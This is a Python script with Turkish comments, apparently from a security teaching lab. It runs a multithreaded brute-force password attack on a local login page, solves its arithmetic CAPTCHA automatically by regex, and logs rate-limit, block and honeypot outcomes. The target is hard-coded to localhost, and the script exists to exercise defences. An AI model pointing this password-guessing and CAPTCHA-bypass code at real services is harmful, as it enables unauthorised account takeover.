# -*- coding: utf-8 -*-
"""
╔══════════════════════════════════════════════════════════════╗
║        THREADED BRUTE FORCE SALDIRI SİMÜLASYONU             ║
║   YALNIZCA EĞİTİM AMAÇLIDIR – SADECE LOCALHOST              ║
╚══════════════════════════════════════════════════════════════╝

Kullanım:
    python attack/threaded_brute_force.py [--threads N] [--delay S] [--user U] [--honeypot]

Örnekler:
    python attack/threaded_brute_force.py                          → Normal saldırı
    python attack/threaded_brute_force.py --threads 4              → 4 paralel thread
    python attack/threaded_brute_force.py --honeypot               → Honeypot tuzağına düş
    python attack/threaded_brute_force.py --threads 4 --honeypot   → Her ikisi birden
"""

import requests
import threading
import queue
import time
import os
import sys
import csv
import argparse
import re
import io
from datetime import datetime

# Windows konsolunda Unicode hatasini onle
if sys.stdout.encoding != 'utf-8':
    sys.stdout = io.TextIOWrapper(sys.stdout.buffer, encoding='utf-8', errors='replace')

from attack_logger import AttackRunClient

# ── RENK VE METİN SABİTLERİ ──────────────────────────
GREEN  = "\033[92m"
RED    = "\033[91m"
YELLOW = "\033[93m"
CYAN   = "\033[96m"
PURPLE = "\033[95m"
DIM    = "\033[2m"
BOLD   = "\033[1m"
RESET  = "\033[0m"
SUCCESS_HINT = "Giriş başarılı"


# ─────────────────────────────────────────────────────────────
# GÜVENLİK KISITLAMASI
# Bu script yalnızca localhost üzerinde çalışacak şekilde
# kilitlenmiştir. Başka bir hedefe yönlendirilemez.
# ─────────────────────────────────────────────────────────────
ALLOWED_HOST = "127.0.0.1"
TARGET_PORT = 5001
TARGET_URL = f"http://{ALLOWED_HOST}:{TARGET_PORT}/auth/login"
HONEYPOT_URL = f"http://{ALLOWED_HOST}:{TARGET_PORT}/admin-panel-secret"

BASE_DIR = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
WORDLIST = os.path.join(os.path.dirname(__file__), "wordlist.txt")
REPORTS_DIR = os.path.join(BASE_DIR, "reports")
REPORT_FILE = os.path.join(REPORTS_DIR, "report.csv")
def banner(username: str, thread_count: int, delay: float, total_passwords: int, honeypot_mode: bool = False):
    hp_line = f"  🍯 Mod       : {RED}{BOLD}HONEYPOT MODU AKTİF — IP Anında Banlanacak!{RESET}" if honeypot_mode else f"  Mod       : {DIM}Normal Brute Force{RESET}"
    print(
        f"""
{CYAN}{BOLD}╔══════════════════════════════════════════════════════════════╗
║        THREADED BRUTE FORCE SALDIRI SİMÜLASYONU             ║
║   YALNIZCA EĞİTİM AMAÇLIDIR – SADECE LOCALHOST              ║
╚══════════════════════════════════════════════════════════════╝{RESET}
  Hedef URL    : {YELLOW}{TARGET_URL}{RESET}
  Kullanıcı    : {YELLOW}{username}{RESET}
  Thread sayısı: {YELLOW}{thread_count}{RESET}
  Gecikme      : {YELLOW}{delay}s / deneme{RESET}
  Wordlist     : {YELLOW}{total_passwords} parola{RESET}
  Rapor        : {YELLOW}{REPORT_FILE}{RESET}
{hp_line}
"""
    )


# ─────────────────────────────────────────────────────────────
# WORDLIST YÜKLE
# ─────────────────────────────────────────────────────────────
def load_wordlist(path: str) -> list[str]:
    if not os.path.exists(path):
        print(f"{RED}[HATA] Wordlist bulunamadı: {path}{RESET}")
        sys.exit(1)
    with open(path, "r", encoding="utf-8") as f:
        passwords = [ln.strip() for ln in f if ln.strip()]
    return passwords


# ─────────────────────────────────────────────────────────────
# PAYLAŞIMLI DURUM
# ─────────────────────────────────────────────────────────────
class AttackState:
    """Thread'ler arasında paylaşılan durum nesnesi."""

    def __init__(self, attack_run: AttackRunClient):
        self.attack_run = attack_run
        self.found_password: str | None = None
        self.stop_event = threading.Event()
        self.print_lock = threading.Lock()
        self.csv_lock = threading.Lock()
        self.counter_lock = threading.Lock()

        # İstatistikler
        self.total_attempts = 0
        self.success_count = 0
        self.blocked_count = 0  # 403 + 429
        self.rate_limited = 0   # 429
        self.forbidden = 0      # 403
        self.errors = 0         # bağlantı/timeout


# ─────────────────────────────────────────────────────────────
# HTTP STATUS → Açıklama
# ─────────────────────────────────────────────────────────────
STATUS_LABELS = {
    200: "200 OK",
    302: "302 REDIRECT",
    403: "403 FORBIDDEN",
    429: "429 TOO MANY REQUESTS",
}


def status_color(code: int) -> str:
    if code == 302:
        return GREEN
    if code == 200:
        return YELLOW
    if code == 429:
        return PURPLE
    if code == 403:
        return RED
    return DIM


# ─────────────────────────────────────────────────────────────
# CAPTCHA OTO-ÇÖZÜCÜ
# login.html'deki: <span class="captcha-question">4 + 7 = ?</span>
# ─────────────────────────────────────────────────────────────
def has_captcha(html: str) -> bool:
    """Response HTML'de CAPTCHA formu var mı?"""
    return "captcha-question" in html


def solve_captcha(html: str) -> int | None:
    """
    HTML'den 'A + B = ?' sorusunu parse et ve cevabı döndür.
    Bulunamazsa None döner.
    """
    match = re.search(r"captcha-question[^>]*>(\d+)\s*\+\s*(\d+)\s*=", html)
    if match:
        return int(match.group(1)) + int(match.group(2))
    return None


# ─────────────────────────────────────────────────────────────
# CSV SATIRI YAZ
# ─────────────────────────────────────────────────────────────
def write_csv_row(state: AttackState, row: dict):
    with state.csv_lock:
        with open(REPORT_FILE, "a", newline="", encoding="utf-8") as f:
            writer = csv.DictWriter(
                f,
                fieldnames=[
                    "timestamp",
                    "thread_id",
                    "password",
                    "status_code",
                    "result",
                    "elapsed_ms",
                ],
            )
            writer.writerow(row)


# ─────────────────────────────────────────────────────────────
# WORKER FONKSİYONU (her thread bu fonksiyonu çalıştırır)
# ─────────────────────────────────────────────────────────────
def worker(
    thread_id: int,
    username: str,
    pw_queue: queue.Queue,
    state: AttackState,
    delay: float,
):
    """
    Kuyruktaki parolaları teker teker alır, login endpoint'ine POST atar.
    stop_event set edildiğinde ya da kuyruk boşaldığında durur.
    """
    sess = requests.Session()

    while not state.stop_event.is_set():
        try:
            password = pw_queue.get(timeout=0.1)
        except queue.Empty:
            break

        t0 = time.time()
        result = "unknown"
        status_code = 0
        captcha_solved = False

        try:
            resp = sess.post(
                TARGET_URL,
                data={"username": username, "password": password},
                headers=state.attack_run.build_login_headers(thread_id=thread_id),
                allow_redirects=True,
                timeout=5,
            )

            if has_captcha(resp.text):
                captcha_answer = solve_captcha(resp.text)
                if captcha_answer is not None:
                    captcha_solved = True
                    resp = sess.post(
                        TARGET_URL,
                        data={
                            "username": username,
                            "password": password,
                            "captcha": str(captcha_answer),
                        },
                        headers=state.attack_run.build_login_headers(thread_id=thread_id),
                        allow_redirects=True,
                        timeout=5,
                    )
                else:
                    result = "CAPTCHA_PARSE_ERROR"

            status_code = resp.status_code
            elapsed_ms = (time.time() - t0) * 1000

            if result != "CAPTCHA_PARSE_ERROR":
                if SUCCESS_HINT in resp.text:
                    result = "SUCCESS"
                elif status_code == 429:
                    result = "RATE_LIMITED"
                elif status_code == 403:
                    result = "FORBIDDEN"
                else:
                    result = "FAIL"

        except requests.exceptions.ConnectionError:
            elapsed_ms = (time.time() - t0) * 1000
            result = "CONNECTION_ERROR"
            status_code = 0
        except requests.exceptions.Timeout:
            elapsed_ms = (time.time() - t0) * 1000
            result = "TIMEOUT"
            status_code = 0

        with state.counter_lock:
            state.total_attempts += 1
            attempt_no = state.total_attempts

            if result == "SUCCESS":
                state.success_count += 1
            elif result == "RATE_LIMITED":
                state.rate_limited += 1
                state.blocked_count += 1
            elif result == "FORBIDDEN":
                state.forbidden += 1
                state.blocked_count += 1
            elif result in ("CONNECTION_ERROR", "TIMEOUT"):
                state.errors += 1

        sc = status_color(status_code)
        status_str = STATUS_LABELS.get(status_code, f"{status_code}")
        tid_str = f"T{thread_id}"
        captcha_tag = f" {PURPLE}[CAPTCHA✓]{RESET}" if captcha_solved else ""

        with state.print_lock:
            if result == "SUCCESS":
                print(
                    f"  {GREEN}{BOLD}[+] #{attempt_no:<4} [{tid_str}] "
                    f"'{password:<20}' → {status_str} ✓ BAŞARILI!{captcha_tag}{RESET}"
                )
            elif result in ("RATE_LIMITED", "FORBIDDEN"):
                print(
                    f"  {sc}[!] #{attempt_no:<4} [{tid_str}] "
                    f"'{password:<20}' → {status_str} ENGELLENDİ{RESET}"
                )
            elif result in ("CONNECTION_ERROR", "TIMEOUT", "CAPTCHA_PARSE_ERROR"):
                print(
                    f"  {RED}[?] #{attempt_no:<4} [{tid_str}] "
                    f"'{password:<20}' → {result}{RESET}"
                )
            else:
                cap_info = (
                    f" {PURPLE}[CAPTCHA çözüldü]{RESET}" if captcha_solved else ""
                )
                print(
                    f"  {DIM}[-] #{attempt_no:<4} [{tid_str}] "
                    f"'{password:<20}' → {status_str} başarısız  "
                    f"({elapsed_ms:.0f}ms){RESET}{cap_info}"
                )

        state.attack_run.log_event(
            attempt_no=attempt_no,
            thread_id=thread_id,
            password=password,
            status_code=status_code,
            result=result,
            elapsed_ms=elapsed_ms,
            captcha_solved=captcha_solved,
        )

        write_csv_row(
            state,
            {
                "timestamp": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
                "thread_id": thread_id,
                "password": password,
                "status_code": status_code,
                "result": result,
                "elapsed_ms": f"{elapsed_ms:.1f}",
            },
        )

        if result == "SUCCESS":
            state.found_password = password
            state.stop_event.set()
            pw_queue.task_done()
            break

        if delay > 0:
            time.sleep(delay)

        pw_queue.task_done()


# ─────────────────────────────────────────────────────────────
# ÖZET YAZDIR
# ─────────────────────────────────────────────────────────────
def print_summary(state: AttackState, duration: float, thread_count: int):
    rps = state.total_attempts / duration if duration > 0 else 0
    print(
        f"""
{CYAN}{'─'*62}
  SALDIRI ÖZETİ
{'─'*62}{RESET}
  Toplam deneme    : {BOLD}{state.total_attempts}{RESET}
  Geçen süre       : {BOLD}{duration:.2f} saniye{RESET}
  İstek/saniye     : {BOLD}{rps:.1f} req/s{RESET}
  Thread sayısı    : {BOLD}{thread_count}{RESET}
  Başarılı giriş   : {GREEN}{BOLD}{state.success_count}{RESET}
  Engellenen (toplam)  : {YELLOW}{BOLD}{state.blocked_count}{RESET}
   ├── Rate Limited (429): {state.rate_limited}
   └── Forbidden   (403): {state.forbidden}
  Bağlantı hatası  : {state.errors}"""
    )

    if state.found_password:
        print(f"  Bulunan parola   : {GREEN}{BOLD}'{state.found_password}'{RESET}")
    else:
        print(f"  Sonuç            : {RED}{BOLD}Parola bulunamadı.{RESET}")

    print(
        f"""  Rapor kaydedildi : {CYAN}{REPORT_FILE}{RESET}
{CYAN}{'─'*62}{RESET}
  Log kayıtları için: {CYAN}http://127.0.0.1:5001/logs{RESET}
  Attack run ekranı : {CYAN}http://127.0.0.1:5001/attacker-logs{RESET}
"""
    )


# ─────────────────────────────────────────────────────────────
# CSV BAŞLIĞI OLUŞTUR
# ─────────────────────────────────────────────────────────────
def init_csv():
    os.makedirs(REPORTS_DIR, exist_ok=True)
    with open(REPORT_FILE, "w", newline="", encoding="utf-8") as f:
        writer = csv.DictWriter(
            f,
            fieldnames=[
                "timestamp",
                "thread_id",
                "password",
                "status_code",
                "result",
                "elapsed_ms",
            ],
        )
        writer.writeheader()


def determine_outcome(state: AttackState) -> str:
    if state.errors == state.total_attempts and state.total_attempts > 0:
        return 'error'
    if state.found_password:
        return 'success_found'
    if state.blocked_count == state.total_attempts and state.total_attempts > 0:
        return 'stopped_blocked'
    return 'completed_no_match'


# ─────────────────────────────────────────────────────────────
# ANA FONKSİYON
# ─────────────────────────────────────────────────────────────
def main():
    parser = argparse.ArgumentParser(
        description="Threaded Brute Force Simülatörü (Eğitim Amaçlı)"
    )
    parser.add_argument(
        "--threads", type=int, default=3, help="Paralel thread sayısı (varsayılan: 3)"
    )
    parser.add_argument(
        "--delay",
        type=float,
        default=0.05,
        help="Her deneme arası gecikme sn (varsayılan: 0.05)",
    )
    parser.add_argument(
        "--user",
        type=str,
        default="admin",
        help="Hedef kullanıcı adı (varsayılan: admin)",
    )
    parser.add_argument(
        "--honeypot",
        action="store_true",
        help="Aktifleştirilirse script önce gizli honeypot URL'sine gider ve IP'yi banlatır.",
    )
    args = parser.parse_args()

    thread_count = max(1, min(args.threads, 10))
    delay = max(0.0, args.delay)
    username = args.user
    honeypot_mode = args.honeypot

    passwords = load_wordlist(WORDLIST)
    banner(username, thread_count, delay, len(passwords), honeypot_mode)
    init_csv()

    # ── HONEYPOT TUZAĞI (saldırıdan önce) ──────────────────
    if honeypot_mode:
        print(f"\n  {RED}{BOLD}🍯 [HONEYPOT] Gizli admin paneli linki keşfedildi, ziyaret ediliyor...{RESET}")
        try:
            r = requests.get(HONEYPOT_URL, timeout=5)
            print(f"  {RED}{BOLD}🍯 [HONEYPOT] IP kara listeye alındı! Sunucu yanıtı: HTTP {r.status_code}{RESET}")
            print(f"  {RED}   Artık bu IP'den yapılacak tüm login denemeleri FORBIDDEN (403) dönecek!{RESET}")
            print(f"  {YELLOW}[*] Şimdi normal saldırıya devam ediliyor (ama IP zaten banlı)...{RESET}\n")
        except Exception as e:
            print(f"  {RED}[HONEYPOT HATA] {e}{RESET}\n")

    attack_run = AttackRunClient(
        script_name='threaded_brute_force.py' + (' [honeypot]' if honeypot_mode else ''),
        target_url=TARGET_URL,
        username=username,
        wordlist_path=WORDLIST,
        wordlist_size=len(passwords),
        thread_count=thread_count,
        delay_seconds=delay,
    )
    attack_run.start()

    pw_queue = queue.Queue()
    for pw in passwords:
        pw_queue.put(pw)

    state = AttackState(attack_run)

    print(f"{CYAN}[*] Saldırı başlatılıyor...{RESET}\n")
    start_time = time.time()

    try:
        threads = []
        for i in range(1, thread_count + 1):
            t = threading.Thread(
                target=worker,
                args=(i, username, pw_queue, state, delay),
                daemon=True,
                name=f"BF-Thread-{i}",
            )
            threads.append(t)
            t.start()

        for t in threads:
            t.join()
    finally:
        duration = time.time() - start_time
        attack_run.finish(
            outcome=determine_outcome(state),
            found_password=state.found_password,
            duration_seconds=duration,
            total_attempts=state.total_attempts,
            success_count=state.success_count,
            blocked_count=state.blocked_count,
            rate_limited_count=state.rate_limited,
            forbidden_count=state.forbidden,
            error_count=state.errors,
        )

    print_summary(state, time.time() - start_time, thread_count)


if __name__ == "__main__":
    main()
